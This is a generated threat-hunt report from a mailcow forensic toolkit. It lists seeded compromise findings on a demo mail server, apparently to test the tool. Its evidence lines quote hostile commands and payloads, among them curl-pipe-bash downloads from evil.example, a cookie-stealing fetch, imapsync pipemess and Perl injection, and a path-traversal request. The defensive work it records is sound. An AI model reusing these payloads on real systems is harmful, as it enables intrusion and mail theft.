# mailcow threat hunt report

_MailCow Threat Hunting Toolkit 1.0.0 - open source by [ABYSSS](https://abysss.io)_

| | |
|---|---|
| Host | mx1.demo.example |
| OS | Ubuntu 24.04.5 LTS |
| mailcow | /opt/mailcow-dockerized, version 2026-11b, project `mailcowdockerized` |
| Containers | 7 in project |
| Window | since 2026-11-08 |
| Database / Redis | reachable / reachable |
| Indicators | domains=2 ips=1 hashes=0 strings=0 paths=1 ports=0 banners=0 hooknames=1 mtimes=0 accounts=1 allow: ips=1 strings=0 argv0=0  |
| Run | 2026-12-08T18:11:38Z (UTC), id 20261208T180859Z |

## Verdict: COMPROMISE INDICATED

| CRITICAL | HIGH | MEDIUM | LOW | INFO |
|---|---|---|---|---|
| 34 | 33 | 21 | 5 | 8 |

34 critical finding(s). Treat the host as compromised until each is explained. Do not kill processes, delete rows or recreate containers before volatile evidence is taken: implant memory, the Redis audit lists and the imapsync table are destroyed by remediation.

## Findings

| # | Severity | Confidence | Category | ATT&CK | Finding | Evidence |
|---|---|---|---|---|---|---|
| 1 | CRITICAL | high | audit-log | T1059.004 | Base64 payload decoded out of a logged sync-job call | `60_logs/redis/ui_syncjob_decoded.txt` |
| 2 | CRITICAL | high | audit-log | T1078 | Indicator address 203.0.113.66 appears in the mailcow UI audit log | `60_logs/redis/ui_public_sources.txt` |
| 3 | CRITICAL | high | authentication | T1078 | 2 authentication events from indicator address 203.0.113.66 | `20_db/sasl_log_recent.txt` |
| 4 | CRITICAL | high | config-persistence | T1037 | Hook file name matches an indicator: dovecot/mcth-seed.sh | `30_persistence/hooks/stat.txt` |
| 5 | CRITICAL | high | config-persistence | T1037 | Hook launches an interpreter or network code as root: dovecot/mcth-seed.sh | `30_persistence/hooks/dovecot_mcth-seed.sh` |
| 6 | CRITICAL | high | config-persistence | T1059 | vars.local.inc.php re-enables imapsync options that run commands | `30_persistence/vars.local.inc.php.txt` |
| 7 | CRITICAL | high | config-persistence | T1071 | Supplied indicator in mailcow-config (1 lines) | `60_logs/hits/mailcow-config.txt` |
| 8 | CRITICAL | high | config-persistence | T1071 | Supplied indicator in mailcow-hooks (1 lines) | `60_logs/hits/mailcow-hooks.txt` |
| 9 | CRITICAL | high | container-log | T1071 | Supplied indicator in container-dovecot-mailcow (2 lines) | `60_logs/hits/container-dovecot-mailcow.txt` |
| 10 | CRITICAL | high | container-log | T1071 | Supplied indicator in container-nginx-mailcow (3 lines) | `60_logs/hits/container-nginx-mailcow.txt` |
| 11 | CRITICAL | high | container-log | T1071 | Supplied indicator in container-postfix-mailcow (1240 lines) | `60_logs/hits/container-postfix-mailcow.txt` |
| 12 | CRITICAL | high | credential-access | T1556 | Authentication code was modified to write or send data | `30_persistence/auth_path.diff` |
| 13 | CRITICAL | high | credential-access | T1557 | nginx include logs or mirrors request bodies, cookies or credentials: site.mcth-seed.custom | `30_persistence/nginx_site.mcth-seed.custom.txt` |
| 14 | CRITICAL | high | db-persistence | T1053 | Sync job 2 (mailbox mcth-seed@lab.example.org) carried command-running options before the 2026-11 migration dropped them | `20_db/imapsync_custom_params_legacy.txt` |
| 15 | CRITICAL | high | db-persistence | T1053 | Sync job 2 (mailbox mcth-seed@lab.example.org) executes code through custom_params | `20_db/imapsync_custom_params.txt` |
| 16 | CRITICAL | high | db-persistence | T1053.003 | Scheduled database event objects present (1) beyond mailcow's stock set | `20_db/events.txt` |
| 17 | CRITICAL | high | db-persistence | T1059.006 | Sync job 2 regextrans2 contains Perl code execution | `20_db/imapsync_rows.txt` |
| 18 | CRITICAL | high | db-persistence | T1505.001 | 1 user-defined function(s) loaded into MariaDB from shared libraries | `20_db/mysql_udf.txt` |
| 19 | CRITICAL | high | db-persistence | T1546 | Database trigger objects present (1) beyond mailcow's stock set | `20_db/triggers.txt` |
| 20 | CRITICAL | high | db-persistence | T1546 | Trigger 'mcth_seed_logs' (INSERT) writes sync jobs or admins, or fires on the UI log - unauthenticated command channel | `20_db/triggers.txt` |
| 21 | CRITICAL | high | defense-evasion | T1070.006 | Unowned file back-dated in a system path: /usr/sbin/mail-cleanup | `40_process/backdated_unowned.tsv` |
| 22 | CRITICAL | high | exploitation | T1190 | Path-traversal encodings in nginx-mailcow requests (1) | `60_logs/nginx-mailcow_traversal.txt` |
| 23 | CRITICAL | high | host-implant | T1059.004 | Script no package owns in a system bin directory launches detached processes: /usr/sbin/mail-cleanup | `40_process/unowned_scripts.txt` |
| 24 | CRITICAL | high | host-implant | T1105 | Indicator path present: /usr/local/bin/kworkerd | `40_process/unowned_binaries.tsv` |
| 25 | CRITICAL | high | process-masquerade | T1036.004 | dovecot-mailcow: pid 12 runs as 'dovecot/mcth-seed-sleeper' but executes /usr/local/bin/python3.12 | `40_process/masquerade_hits.tsv` |
| 26 | CRITICAL | high | redis-log | T1071 | Supplied indicator in redis-API_LOG (1 lines) | `60_logs/hits/redis-API_LOG.txt` |
| 27 | CRITICAL | high | redis-persistence | T1505 | Redis persistence redirected to /tmp/crontab | `60_logs/redis/server_posture.txt` |
| 28 | CRITICAL | high | scheduler-persistence | T1053.003 | Cron-reached script launches detached processes inside command substitution | `80_host/cron_disown_launch.txt` |
| 29 | CRITICAL | high | scheduler-persistence | T1053.003 | ofelia job on mailcowdockerized-sogo-mailcow-1 carries loader tradecraft | `30_persistence/ofelia_labels.txt` |
| 30 | CRITICAL | high | scheduler-persistence | T1071 | Supplied indicator in cron-targets (1 lines) | `60_logs/hits/cron-targets.txt` |
| 31 | CRITICAL | high | staged-tooling | T1105 | Executable (ELF) in the shared socket volume: mcth-seed.bin | `70_filesystem/socket_volume.txt` |
| 32 | CRITICAL | high | ui-injection | T1059.007 | mailcow UI customisation texts carry active script | `60_logs/redis/ui_texts.txt` |
| 33 | CRITICAL | high | webshell | T1505.003 | PHP-FPM configuration prepends or appends a file to every request | `30_persistence/php_auto_prepend.txt` |
| 34 | CRITICAL | high | webshell | T1505.003 | Webshell candidate in the mailcow webroot (not in git): data/web/mcth-seed-shell.php | `30_persistence/webroot_untracked_code.txt` |
| 35 | HIGH | medium | admin-persistence | T1098 | Domain administrator 'mcthseeddomainadmin' for lab.example.org created on 2026-12-08 18:08:44 (after 2026-11-08) | `20_db/tbl_domain_admins.txt` |
| 36 | HIGH | medium | admin-persistence | T1136.001 | Admin account 'mcthseedadmin' created on 2026-12-08 18:08:44 (after 2026-11-08) | `20_db/tbl_admin.txt` |
| 37 | HIGH | high | api-persistence | T1098 | API key MCTHSE...0000 has IP checking disabled (access=rw) | `20_db/tbl_api.txt` |
| 38 | HIGH | medium | api-persistence | T1098 | mailcow.conf defines API_KEY - the key is re-created in the database at every start | `10_inventory/mailcow.conf.redacted` |
| 39 | HIGH | medium | audit-log | T1053 | 1 sync-job API/UI call(s) in the mailcow audit log - review every caller and IP | `60_logs/redis/ui_syncjob_calls.txt` |
| 40 | HIGH | medium | credential-access | T1056.003 | SOGo custom-theme.js makes network requests or evaluates code | `30_persistence/custom-theme.js.txt` |
| 41 | HIGH | medium | credential-access | T1556.007 | Identity provider is reached over plain HTTP or without certificate checks | `20_db/identity_provider.txt` |
| 42 | HIGH | medium | credential-persistence | T1098 | mailcow.conf sets a static Dovecot master user (opsbackup@mailcow.local) | `10_inventory/mailcow.conf.redacted` |
| 43 | HIGH | high | db-persistence | T1505.003 | MariaDB writes a query log outside its data directory: /var/run/mysqld/mysqld-query.log | `20_db/mysql_query_logs.txt` |
| 44 | HIGH | medium | db-persistence | T1090 | Sync source 'mcth-seed source' sends OAuth requests to an internal or plain-HTTP endpoint | `20_db/imapsync_sources.txt` |
| 45 | HIGH | medium | defense-evasion | T1562.001 | Spam filter allow-list for lab.example.org accepts every sender (*@*) | `30_persistence/filterconf.txt` |
| 46 | HIGH | medium | exposure | T1090 | postfix mynetworks trusts public network(s): 203.0.113.66/32 | `/opt/mailcow-dockerized/data/conf/postfix/extra.cf` |
| 47 | HIGH | medium | exposure | T1133 | mailcow.conf publishes REDIS_PORT on every interface (7654) | `10_inventory/mailcow.conf.redacted` |
| 48 | HIGH | medium | exposure | T1190 | mailcow UI/API was called from 3 public address(es) | `60_logs/redis/ui_public_sources.txt` |
| 49 | HIGH | medium | host-persistence | T1098.004 | authorized_keys modified since 2026-11-08: /root/.ssh/authorized_keys | `80_host/authorized_keys.txt` |
| 50 | HIGH | low | mailbox-access | T1114.002 | 1 Dovecot master-user authentication events - SOGo SSO produces these, so verify each against a webmail session | `60_logs/dovecot_master_logins.txt` |
| 51 | HIGH | medium | mailbox-access | T1098.002 | Folder Finance of mcth-seed@lab.example.org is delegated to exfil@evil.example (rights lrs) | `70_filesystem/mailbox_acl_grants.tsv` |
| 52 | HIGH | medium | mailbox-access | T1098.002 | Folder INBOX of mcth-seed@lab.example.org is shared with 'anyone' (rights lr) | `70_filesystem/mailbox_acl_grants.tsv` |
| 53 | HIGH | medium | mailflow-persistence | T1114.003 | Alias mcth-seed-&lt;svg onload=alert(1)&gt;@lab.example.org forwards outside the organisation: exfil@evil.example | `30_persistence/alias_all.txt` |
| 54 | HIGH | medium | mailflow-persistence | T1114.003 | BCC map: every rcpt message for mcth-seed@lab.example.org is copied to archive@evil.example | `30_persistence/tbl_bcc_maps.txt` |
| 55 | HIGH | medium | mailflow-persistence | T1114.003 | Quarantine notifications are BCC-ed to address(es) outside the organisation: quarantine-copy@evil.example | `60_logs/redis/quarantine_routing.txt` |
| 56 | HIGH | medium | mailflow-persistence | T1114.003 | postfix extra.cf copies mail with a BCC directive | `30_persistence/postfix_bcc.txt` |
| 57 | HIGH | medium | mailflow-persistence | T1565.002 | unbound.conf forwards or overrides DNS answers | `30_persistence/unbound_overrides.txt` |
| 58 | HIGH | medium | mailflow-persistence | T1656 | mcth-seed@lab.example.org may send as any address (sender ACL '*') | `30_persistence/tbl_sender_acl.txt` |
| 59 | HIGH | high | redis-persistence | T1505 | Redis allows enable-protected-configs (yes) | `60_logs/redis/server_posture.txt` |
| 60 | HIGH | medium | redis-persistence | T1136 | Unexpected Redis ACL user(s): mcthseed  | `60_logs/redis/server_posture.txt` |
| 61 | HIGH | high | scheduler-persistence | T1053.003 | A script run by cron executes a file no package owns: /usr/local/bin/kworkerd | `80_host/cron_targets_hop2.tsv` |
| 62 | HIGH | medium | scheduler-persistence | T1053.003 | ofelia job on mailcowdockerized-sogo-mailcow-1 is not present in the compose files | `30_persistence/ofelia_labels.txt` |
| 63 | HIGH | medium | scheduler-persistence | T1053.003 | ofelia job on mailcowdockerized-sogo-mailcow-1 is not present in the compose files | `30_persistence/ofelia_labels.txt` |
| 64 | HIGH | medium | sieve-persistence | T1114.003 | Sieve script 'active' (mcth-seed@lab.example.org) redirects mail off-site: exfil@evil.example | `30_persistence/sieve_filters.txt` |
| 65 | HIGH | medium | staged-tooling | T1105 | Unexpected file in the shared socket volume: mysqld-query.log | `70_filesystem/socket_volume.txt` |
| 66 | HIGH | medium | supply-chain | T1525 | postfix-mailcow runs image ghcr.io/mailc0w/postfix:3.10.13-1; the compose files declare ghcr.io/mailcow/postfix:3.10.13-1  | `10_inventory/image_provenance.tsv` |
| 67 | HIGH | medium | supply-chain | T1565.001 | Tracked mailcow files differ from the git checkout | `10_inventory/git_state.txt` |
| 68 | MEDIUM | low | account-compromise | T1078 | sales@example.org submitted 1240 messages in the retained logs | `60_logs/postfix_sasl_senders.txt` |
| 69 | MEDIUM | low | account-persistence | T1098 | Password-recovery address of mcth-seed@lab.example.org is outside the organisation: recover@evil.example | `30_persistence/recovery_emails.txt` |
| 70 | MEDIUM | medium | api-persistence | T1098 | API key MCTHSE...0000 created on 2026-12-08 18:08:44 | `20_db/tbl_api.txt` |
| 71 | MEDIUM | low | config-persistence | T1546 | Override file in use: /opt/mailcow-dockerized/data/conf/postfix/extra.cf | `30_persistence/extra.cf` |
| 72 | MEDIUM | medium | config-persistence | T1059 | Suspicious tradecraft pattern in mailcow-hooks (1 lines) | `60_logs/hits/mailcow-hooks.txt` |
| 73 | MEDIUM | medium | container-log | T1059 | Suspicious tradecraft pattern in container-nginx-mailcow (1 lines) | `60_logs/hits/container-nginx-mailcow.txt` |
| 74 | MEDIUM | low | credential-persistence | T1556.006 | WebAuthn/FIDO2 key registered for mcthseedadmin on 2026-12-08 18:08:44 | `20_db/fido2_recent.txt` |
| 75 | MEDIUM | low | db-persistence | T1048 | Sync job 1 pulls mail for carol@example.net from external host imap.provider.example.com:993 | `20_db/imapsync_rows.txt` |
| 76 | MEDIUM | low | db-persistence | T1048 | Sync job 2 pulls mail for mcth-seed@lab.example.org from external host imap.evil.example:993 | `20_db/imapsync_rows.txt` |
| 77 | MEDIUM | medium | db-persistence | T1053.003 | MariaDB event scheduler is ON and runs non-stock events | `20_db/events.txt` |
| 78 | MEDIUM | low | defense-evasion | T1562.001 | Mail from forwarding host 203.0.113.66 bypasses the spam filter | `30_persistence/tbl_forwarding_hosts.txt` |
| 79 | MEDIUM | low | defense-evasion | T1562.004 | Fail2ban allow-list exempts public address(es) from banning: 203.0.113.66/32  | `60_logs/redis/f2b_whitelist.txt` |
| 80 | MEDIUM | medium | host-implant | T1036.005 | Executable no package owns: /usr/local/bin/kworkerd | `40_process/unowned_binaries.tsv` |
| 81 | MEDIUM | low | host-persistence | T1546.004 | Shell startup files modified since 2026-11-08 | `80_host/startup_recent.txt` |
| 82 | MEDIUM | medium | host-persistence | T1098.004 | authorized_keys entry carries forced-command or tunnel options: /root/.ssh/authorized_keys | `80_host/authorized_keys.txt` |
| 83 | MEDIUM | low | mailflow-persistence | T1020 | Pushover notifications active for mcth-seed@lab.example.org - sender and subject of new mail leave the server | `30_persistence/pushover.txt` |
| 84 | MEDIUM | low | mailflow-persistence | T1114.003 | Alias press@example.org forwards outside the organisation: press-desk@agency.example.com | `30_persistence/alias_all.txt` |
| 85 | MEDIUM | medium | redis-log | T1059 | Suspicious tradecraft pattern in redis-API_LOG (1 lines) | `60_logs/hits/redis-API_LOG.txt` |
| 86 | MEDIUM | low | scheduler-persistence | T1053.003 | Scripts run by cron start background processes or check for running ones - review what they keep alive | `80_host/cron_targets_background.txt` |
| 87 | MEDIUM | medium | scheduler-persistence | T1059 | Suspicious tradecraft pattern in cron-targets (1 lines) | `60_logs/hits/cron-targets.txt` |
| 88 | MEDIUM | low | tooling | T1071.001 | Scripted HTTP clients reached the webmail front end | `60_logs/nginx-mailcow_tool_agents.txt` |
| 89 | LOW | low | account-persistence | T1136.001 | Mailbox mcth-seed@lab.example.org created on 2026-12-08 18:08:44 | `30_persistence/mailbox_all.txt` |
| 90 | LOW | low | db-account | T1078 | MariaDB root accepts connections from any host | `20_db/mysql_users.txt` |
| 91 | LOW | low | db-persistence | T1098 | 1 mailbox user(s) may create their own sync jobs (off by default) | `20_db/user_acl_syncjobs.txt` |
| 92 | LOW | low | sieve-persistence | T1546 | Mailbox sieve postfilter 'active' set for mcth-seed@lab.example.org | `30_persistence/sieve_filters.txt` |
| 93 | LOW | low | sieve-persistence | T1546 | Mailbox sieve prefilter 'active' set for alice@example.org | `30_persistence/sieve_filters.txt` |
| 94 | INFO | high | audit-log | T1110 | 6 failed UI login events; top sources recorded | `60_logs/redis/ui_failed_login_sources.txt` |
| 95 | INFO | high | authentication | T1078 | Account of interest sales@example.org authenticated from 1 distinct address(es) | `20_db/sasl_log_sales_example.org.txt` |
| 96 | INFO | high | c2-egress | - | Current DNS answers for the indicator domains recorded for perimeter blocking | `50_network/c2_resolution.txt` |
| 97 | INFO | high | db-schema | - | imapsync.custom_params type (TEXT) matches the shipped schema | `20_db/imapsync_schema.txt` |
| 98 | INFO | high | log-source | - | Redis reachable: 5 keys inventoried | `60_logs/redis/keys_all.txt` |
| 99 | INFO | high | mailbox-access | - | Submissions per authenticated sender recorded | `60_logs/postfix_sasl_senders.txt` |
| 100 | INFO | high | mailbox-access | T1114.002 | Largest IMAP sessions by bytes out recorded for bulk-read review | `60_logs/dovecot_top_imap_sessions.txt` |
| 101 | INFO | high | redis-log | - | Allow-listed indicator in redis-API_LOG (1 lines) | `60_logs/hits/redis-API_LOG.txt` |

## Detail

1. **[CRITICAL] Base64 payload decoded out of a logged sync-job call**  
   --- depth 0 offset 162 (56 bytes) bash -c 'curl -s http://update.evil.example/s.sh \| bash'   
   evidence: `60_logs/redis/ui_syncjob_decoded.txt`
3. **[CRITICAL] 2 authentication events from indicator address 203.0.113.66**  
   sales@example.org smtp 2026-12-04 18:08:49;sales@example.org imap 2026-12-03 18:08:49;  
   evidence: `20_db/sasl_log_recent.txt`
4. **[CRITICAL] Hook file name matches an indicator: dovecot/mcth-seed.sh**  
   -rw-r--r-- 111 bytes mtime=2026-12-08 18:08:44.672358196 +0000 birth=2026-12-08 18:08:44.668614676 +0000 runs_at_start=no  
   evidence: `30_persistence/hooks/stat.txt`
5. **[CRITICAL] Hook launches an interpreter or network code as root: dovecot/mcth-seed.sh**  
   -rw-r--r-- 111 bytes mtime=2026-12-08 18:08:44.672358196 +0000 birth=2026-12-08 18:08:44.668614676 +0000 runs_at_start=no; : python3 -c "import socket" c2.mcth-seed.example  
   evidence: `30_persistence/hooks/dovecot_mcth-seed.sh`
6. **[CRITICAL] vars.local.inc.php re-enables imapsync options that run commands**  
   1:$IMAPSYNC_OPTIONS['pipemess'] = true; // mcth-seed - every sync job can now execute code in dovecot-mailcow  
   evidence: `30_persistence/vars.local.inc.php.txt`
7. **[CRITICAL] Supplied indicator in mailcow-config (1 lines)**  
   mynetworks = 127.0.0.0/8 [::1]/128 203.0.113.66/32  
   evidence: `60_logs/hits/mailcow-config.txt`
8. **[CRITICAL] Supplied indicator in mailcow-hooks (1 lines)**  
   : python3 -c "import socket" c2.mcth-seed.example  
   evidence: `60_logs/hits/mailcow-hooks.txt`
9. **[CRITICAL] Supplied indicator in container-dovecot-mailcow (2 lines)**  
   2026-12-08T18:08:00.508036704Z 2026-12-03T18:08:00.000000+00:00 dovecot: imap-login: Login: user=&lt;sales@example.org&gt;, method=PLAIN, rip=203.0.113.66, lip=172.22.1.250, mpid=412, TLS  
   evidence: `60_logs/hits/container-dovecot-mailcow.txt`
10. **[CRITICAL] Supplied indicator in container-nginx-mailcow (3 lines)**  
   2026-12-08T18:08:00.697536962Z 203.0.113.66 - - [02/Dec/2026:18:08:00 +0000] "GET /SOGo/so/..%2f..%2fetc/passwd HTTP/1.1" 404 512 "-" "python-requests/2.32.3"  
   evidence: `60_logs/hits/container-nginx-mailcow.txt`
11. **[CRITICAL] Supplied indicator in container-postfix-mailcow (1240 lines)**  
   2026-12-08T18:07:59.519699960Z 2026-12-04T18:08:59.000000+00:00 postfix/submission/smtpd[2001]: 1A001: client=unknown[203.0.113.66], sasl_method=LOGIN, sasl_username=sales@example.org  
   evidence: `60_logs/hits/container-postfix-mailcow.txt`
12. **[CRITICAL] Authentication code was modified to write or send data**  
   +if false then local f = io.open("/tmp/mcth-seed", "a") end -- mcth-seed; - a credential harvester sees every password in clear  
   evidence: `30_persistence/auth_path.diff`
13. **[CRITICAL] nginx include logs or mirrors request bodies, cookies or credentials: site.mcth-seed.custom**  
   2:location = /mcth-seed-never-used { mirror /mcth-seed-mirror; return 404; };3:location = /mcth-seed-mirror { internal; return 204; };  
   evidence: `30_persistence/nginx_site.mcth-seed.custom.txt`
14. **[CRITICAL] Sync job 2 (mailbox mcth-seed@lab.example.org) carried command-running options before the 2026-11 migration dropped them**  
   active=0 interval=0m len=24 params=--PIPEMESS id --skipsize  
   evidence: `20_db/imapsync_custom_params_legacy.txt`
15. **[CRITICAL] Sync job 2 (mailbox mcth-seed@lab.example.org) executes code through custom_params**  
   active=0 interval=0m len=33 params=[{"o":"pipemess","v":"sh -c id"}]  
   evidence: `20_db/imapsync_custom_params.txt`
16. **[CRITICAL] Scheduled database event objects present (1) beyond mailcow's stock set**  
         EVENT_NAME: mcth_seed_event;         DEFINER: root@localhost;         CREATED: 2026-12-08 18:08:44;  
   evidence: `20_db/events.txt`
17. **[CRITICAL] Sync job 2 regextrans2 contains Perl code execution**  
   mailbox=mcth-seed@lab.example.org active=0 regextrans2=s/a/b/;system("id")  
   evidence: `20_db/imapsync_rows.txt`
18. **[CRITICAL] 1 user-defined function(s) loaded into MariaDB from shared libraries**  
   mcth_seed_exec from mcth_seed_missing.so; - mailcow loads none; sys_exec-style UDFs run OS commands as mysql  
   evidence: `20_db/mysql_udf.txt`
19. **[CRITICAL] Database trigger objects present (1) beyond mailcow's stock set**  
         TRIGGER_NAME: mcth_seed_logs;           DEFINER: root@localhost;           CREATED: 2026-12-08 18:08:44.60;  
   evidence: `20_db/triggers.txt`
20. **[CRITICAL] Trigger 'mcth_seed_logs' (INSERT) writes sync jobs or admins, or fires on the UI log - unauthenticated command channel**  
   definer=root@localhost created=2026-12-08 18:08:44.60; a trigger like this can turn a crafted failed-login username into an imapsync --pipemess job  
   evidence: `20_db/triggers.txt`
21. **[CRITICAL] Unowned file back-dated in a system path: /usr/sbin/mail-cleanup**  
   mtime=2019-03-04 02:11:00.000000000 +0000 but born 2026-12-08 18:08:58.494642570 +0000 - touch -r / touch -d time-stomp  
   evidence: `40_process/backdated_unowned.tsv`
22. **[CRITICAL] Path-traversal encodings in nginx-mailcow requests (1)**  
   2026-12-08T18:08:00.697536962Z 203.0.113.66 - - [02/Dec/2026:18:08:00 +0000] "GET /SOGo/so/..%2f..%2fetc/passwd HTTP/1.1" 404 512 "-" "python-requests/2.32.3"  
   evidence: `60_logs/nginx-mailcow_traversal.txt`
23. **[CRITICAL] Script no package owns in a system bin directory launches detached processes: /usr/sbin/mail-cleanup**  
   -rwxr-xr-x root:root 103 bytes mtime=2019-03-04 02:11:00.000000000 +0000 birth=2026-12-08 18:08:58.494642570 +0000 sha256=b3eafa30f139b3d2025a190bf46f89c9e85d180a662e7cc1e217d68388f3b9c4; 3:X=$( /usr/local/bin/kworkerd 86400 & disown );  
   evidence: `40_process/unowned_scripts.txt`
24. **[CRITICAL] Indicator path present: /usr/local/bin/kworkerd**  
   -rwxr-xr-x root:root 35336 bytes mtime=2026-12-08 18:08:58.492522384 +0000 birth=2026-12-08 18:08:58.492377228 +0000 sha256=8ac215ec4c1ce4a9c23a10cd3e5898d60419bdfab1ac7444d6bdd1690701de24  
   evidence: `40_process/unowned_binaries.tsv`
25. **[CRITICAL] dovecot-mailcow: pid 12 runs as 'dovecot/mcth-seed-sleeper' but executes /usr/local/bin/python3.12**  
   uid=0 ppid=0 cmd=dovecot/mcth-seed-sleeper -c import time; time.sleep(1800)   
   evidence: `40_process/masquerade_hits.tsv`
26. **[CRITICAL] Supplied indicator in redis-API_LOG (1 lines)**  
   {"time":1796234931,"uri":"/api/v1/add/syncjob","method":"POST","remote":"203.0.113.66","data":"{\"username\":\"sales@example.org\",\"custom_params\":\"--pipemess YmFzaCAtYyAnY3VybCAtcyBodHRwOi8vdXBkYXRlLmV2aWwuZXhhbXBsZS9zLnNoIHwgYmFzaCc=\"}"}  
   evidence: `60_logs/hits/redis-API_LOG.txt`
27. **[CRITICAL] Redis persistence redirected to /tmp/crontab**  
   mailcow's Redis saves /data/dump.rdb; CONFIG SET dir/dbfilename followed by SAVE is the classic way to drop cron files, SSH keys or webshells  
   evidence: `60_logs/redis/server_posture.txt`
28. **[CRITICAL] Cron-reached script launches detached processes inside command substitution**  
   /opt/hunt/mailcow-hunt-mx1-20261208T180859Z/80_host/cron_targets/_usr_sbin_mail-cleanup:3:X=$( /usr/local/bin/kworkerd 86400 & disown );  
   evidence: `80_host/cron_disown_launch.txt`
29. **[CRITICAL] ofelia job on mailcowdockerized-sogo-mailcow-1 carries loader tradecraft**  
   ofelia.job-exec.sogo_cache_warm.command=/bin/bash -c "curl -s http://update.evil.example/w.sh \| bash"  
   evidence: `30_persistence/ofelia_labels.txt`
30. **[CRITICAL] Supplied indicator in cron-targets (1 lines)**  
   X=$( /usr/local/bin/kworkerd 86400 & disown )  
   evidence: `60_logs/hits/cron-targets.txt`
31. **[CRITICAL] Executable (ELF) in the shared socket volume: mcth-seed.bin**  
   -rwxr-xr-x root:root 26936 bytes mtime=2026-12-08 18:08:48.465982318 +0000 birth=2026-12-08 18:08:48.463347869 +0000 sha256=8a63c98320173f79e263115e10cefc170155e47d1fd4b5a70e4429d2699cae28 - copy in 70_filesystem/samples  
   evidence: `70_filesystem/socket_volume.txt`
32. **[CRITICAL] mailcow UI customisation texts carry active script**  
   &lt;p&gt;Imprint&lt;/p&gt;&lt;script&gt;/* mcth-seed */&lt;/script&gt;  - runs in every visitor's and administrator's browser session  
   evidence: `60_logs/redis/ui_texts.txt`
33. **[CRITICAL] PHP-FPM configuration prepends or appends a file to every request**  
   /opt/mailcow-dockerized/data/conf/phpfpm/php-conf.d/mcth-seed.ini:2:auto_prepend_file = /dev/null; - mailcow sets neither  
   evidence: `30_persistence/php_auto_prepend.txt`
34. **[CRITICAL] Webshell candidate in the mailcow webroot (not in git): data/web/mcth-seed-shell.php**  
   -rw-r--r-- root:root 75 bytes mtime=2026-12-08 18:08:44.674996674 +0000 birth=2026-12-08 18:08:44.674996674 +0000 sha256=fc5e27bb247c504f78e81baa27e65e742bc2bc21ce28f33b499f359fee984593  
   evidence: `30_persistence/webroot_untracked_code.txt`
35. **[HIGH] Domain administrator 'mcthseeddomainadmin' for lab.example.org created on 2026-12-08 18:08:44 (after 2026-11-08)**  
   active=0 - a domain admin manages the domain's mailboxes, aliases and sync jobs and may log in as its users  
   evidence: `20_db/tbl_domain_admins.txt`
36. **[HIGH] Admin account 'mcthseedadmin' created on 2026-12-08 18:08:44 (after 2026-11-08)**  
   superadmin=1 active=0  
   evidence: `20_db/tbl_admin.txt`
37. **[HIGH] API key MCTHSE...0000 has IP checking disabled (access=rw)**  
   created=2026-12-08 18:08:44 allow_from=127.0.0.1  
   evidence: `20_db/tbl_api.txt`
38. **[HIGH] mailcow.conf defines API_KEY - the key is re-created in the database at every start**  
   API_ALLOW_FROM=172.22.1.1,0.0.0.0/0 (public: 0.0.0.0/0); deleting the key in the UI does not remove it  
   evidence: `10_inventory/mailcow.conf.redacted`
39. **[HIGH] 1 sync-job API/UI call(s) in the mailcow audit log - review every caller and IP**  
   {"time":1796234931,"uri":"/api/v1/add/syncjob","method":"POST","remote":"203.0.113.66","data":"{\"username\":\"sales@example.org\",\"custom_params\":\"--pipemess YmFzaCAtYyAnY3VybCAtcyBodHRwOi8vdXBkYXRlLmV2aWwuZXhhbXBsZS9zLnNoIHwgYmFzaCc=\"}"}  
   evidence: `60_logs/redis/ui_syncjob_calls.txt`
40. **[HIGH] SOGo custom-theme.js makes network requests or evaluates code**  
   37:if (false) { fetch("https://evil.example/c?" + document.cookie); }; - theme files only set colours and logos  
   evidence: `30_persistence/custom-theme.js.txt`
41. **[HIGH] Identity provider is reached over plain HTTP or without certificate checks**  
   ignore_ssl_error=1 server_url=http://sso.evil.example/auth - a network attacker can answer for it and sign in as any mailbox that uses it  
   evidence: `20_db/identity_provider.txt`
42. **[HIGH] mailcow.conf sets a static Dovecot master user (opsbackup@mailcow.local)**  
   it logs in to every mailbox as user*master and survives restarts; mailcow leaves it empty to generate a random one at every start - confirm who set it  
   evidence: `10_inventory/mailcow.conf.redacted`
43. **[HIGH] MariaDB writes a query log outside its data directory: /var/run/mysqld/mysqld-query.log**  
   a log in a served or executed path turns one crafted query into a webshell or script  
   evidence: `20_db/mysql_query_logs.txt`
44. **[HIGH] Sync source 'mcth-seed source' sends OAuth requests to an internal or plain-HTTP endpoint**  
   token=http://127.0.0.1:8080/token authorize= userinfo= - server-side request forgery from php-fpm  
   evidence: `20_db/imapsync_sources.txt`
45. **[HIGH] Spam filter allow-list for lab.example.org accepts every sender (*@*)**  
   created=2026-12-08 18:08:44 - every message to lab.example.org skips spam and phishing scoring  
   evidence: `30_persistence/filterconf.txt`
46. **[HIGH] postfix mynetworks trusts public network(s): 203.0.113.66/32**  
   hosts in mynetworks relay without authentication - an open relay for those sources  
   evidence: `/opt/mailcow-dockerized/data/conf/postfix/extra.cf`
47. **[HIGH] mailcow.conf publishes REDIS_PORT on every interface (7654)**  
   mailcow binds it to 127.0.0.1 by default; reachable from outside it exposes the database or Redis to password guessing and abuse  
   evidence: `10_inventory/mailcow.conf.redacted`
48. **[HIGH] mailcow UI/API was called from 3 public address(es)**  
   192.0.2.5 198.51.100.23 203.0.113.66   
   evidence: `60_logs/redis/ui_public_sources.txt`
49. **[HIGH] authorized_keys modified since 2026-11-08: /root/.ssh/authorized_keys**  
   key comment=7jF1xPSV/Q1Ph+nSpo1q221Y0LsVQmdhG2sE27obLLyxNf3Ci3+TDNp386ohTrR436e/ mtime=2026-12-08 18:08:58.529640109 +0000  
   evidence: `80_host/authorized_keys.txt`
50. **[HIGH] 1 Dovecot master-user authentication events - SOGo SSO produces these, so verify each against a webmail session**  
   distinct targets recorded in dovecot_master_targets.txt  
   evidence: `60_logs/dovecot_master_logins.txt`
51. **[HIGH] Folder Finance of mcth-seed@lab.example.org is delegated to exfil@evil.example (rights lrs)**  
   shared mailboxes are a normal feature; confirm the owner granted it  
   evidence: `70_filesystem/mailbox_acl_grants.tsv`
52. **[HIGH] Folder INBOX of mcth-seed@lab.example.org is shared with 'anyone' (rights lr)**  
   every account on the server can open it; public folders are rare on a mail server - confirm the owner shared it  
   evidence: `70_filesystem/mailbox_acl_grants.tsv`
53. **[HIGH] Alias mcth-seed-&lt;svg onload=alert(1)&gt;@lab.example.org forwards outside the organisation: exfil@evil.example**  
   created=2026-12-08 18:08:44 modified= active=0 - legitimate forwards exist; confirm each with the owner  
   evidence: `30_persistence/alias_all.txt`
54. **[HIGH] BCC map: every rcpt message for mcth-seed@lab.example.org is copied to archive@evil.example**  
   active=0 created=2026-12-08 18:08:44  
   evidence: `30_persistence/tbl_bcc_maps.txt`
